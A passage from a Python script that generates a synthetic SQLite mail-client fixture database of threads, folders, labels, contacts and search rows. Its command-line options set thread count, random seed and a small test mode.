            tc_rows.append((tid, cj["id"], int(in_all_mail), int(cj["_u"] > 0), lmrt, lmst))
            c = a["cats"][cj["path"]]
            c["total"] += 1
            c["unread"] += int(cj["_u"] > 0)
        cats_str = " ".join((c["role"] or c["path"]) for c in tfolders + tlabels)
        search_rows.append((search_row, tid, tjson["subject"],
                            " ".join(p["email"] for m in thread_msgs for p in m["to"]),
                            " ".join(p["email"] for m in thread_msgs for p in m["from"]),
                            cats_str, " ".join(m["snippet"][:200] for m in thread_msgs)))
        stats["messages"] += len(thread_msgs)
        if len(msg_rows) > 20000:
            flush()
            if verbose:
                el = time.time() - started
                print(f"  {ti + 1}/{threads} threads, {stats['messages']} messages, {el:.0f}s", file=sys.stderr)
    flush()

    for a in accounts:
        for path, c in a["cats"].items():
            j = c["json"]
            if j["__cls"] == "Folder":
                j["localStatus"]["uidnext"] = c["uid"] + 1
                j["localStatus"]["messageCount"] = c["uid"]
            db.execute(f"INSERT INTO {c['kind']} (id,accountId,version,data,path,role) VALUES (?,?,?,?,?,?)",
                       (j["id"], a["id"], 1, dumps(j), j["path"], j["role"]))
            db.execute("INSERT INTO ThreadCounts (categoryId,unread,total) VALUES (?,?,?)",
                       (j["id"], c["unread"], c["total"]))
    crow = []
    for i, ((aid, email), (name, refs)) in enumerate(sorted(contacts.items())):
        cid = hid(aid, email, length=40)
        data = {"__cls": "Contact", "aid": aid, "email": email, "gis": [], "id": cid, "info": {},
                "name": name, "refs": refs, "s": "mail", "v": 1}
        crow.append((cid, dumps(data), aid, email, 1, refs, 0, "mail"))
        db.execute("INSERT INTO ContactSearch (rowid,content_id,content) VALUES (?,?,?)",
                   (i + 1, cid, f"{name} {email}"))
    db.executemany("INSERT INTO Contact (id,data,accountId,email,version,refs,hidden,source) VALUES (?,?,?,?,?,?,?,?)", crow)
    db.execute("INSERT INTO _State (id,value) VALUES ('VACUUM_TIME', ?)", (str(NOW),))
    db.commit()
    db.execute("PRAGMA journal_mode=DELETE")
    db.execute("VACUUM")
    db.close()
    if verbose:
        size = out.stat().st_size / 1e6
        print(f"wrote {out}: {stats['threads']} threads, {stats['messages']} messages, "
              f"{len(contacts)} contacts, {size:.1f} MB in {time.time() - started:.0f}s", file=sys.stderr)


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description=__doc__.split("\n")[0])
    ap.add_argument("--out", type=Path, default=REPO / "build" / "fixtures" / "edgehill.db")
    ap.add_argument("--threads", type=int, default=100_000)
    ap.add_argument("--small", action="store_true", help="few hundred threads (fast tests); default out tests/fixtures/db/small.db")
    ap.add_argument("--seed", type=int, default=1)
    ap.add_argument("--body-ratio", type=float, default=0.9, help="fraction of messages with a fetched body")
    ap.add_argument("--quiet", action="store_true")
    args = ap.parse_args(argv)
    if args.small:
        if args.threads == 100_000:
            args.threads = 140
        if args.out == REPO / "build" / "fixtures" / "edgehill.db":
            args.out = REPO / "tests" / "fixtures" / "db" / "small.db"
    build(args.out, args.threads, args.seed, args.body_ratio, not args.quiet)
    return 0


if __name__ == "__main__":
    sys.exit(main())
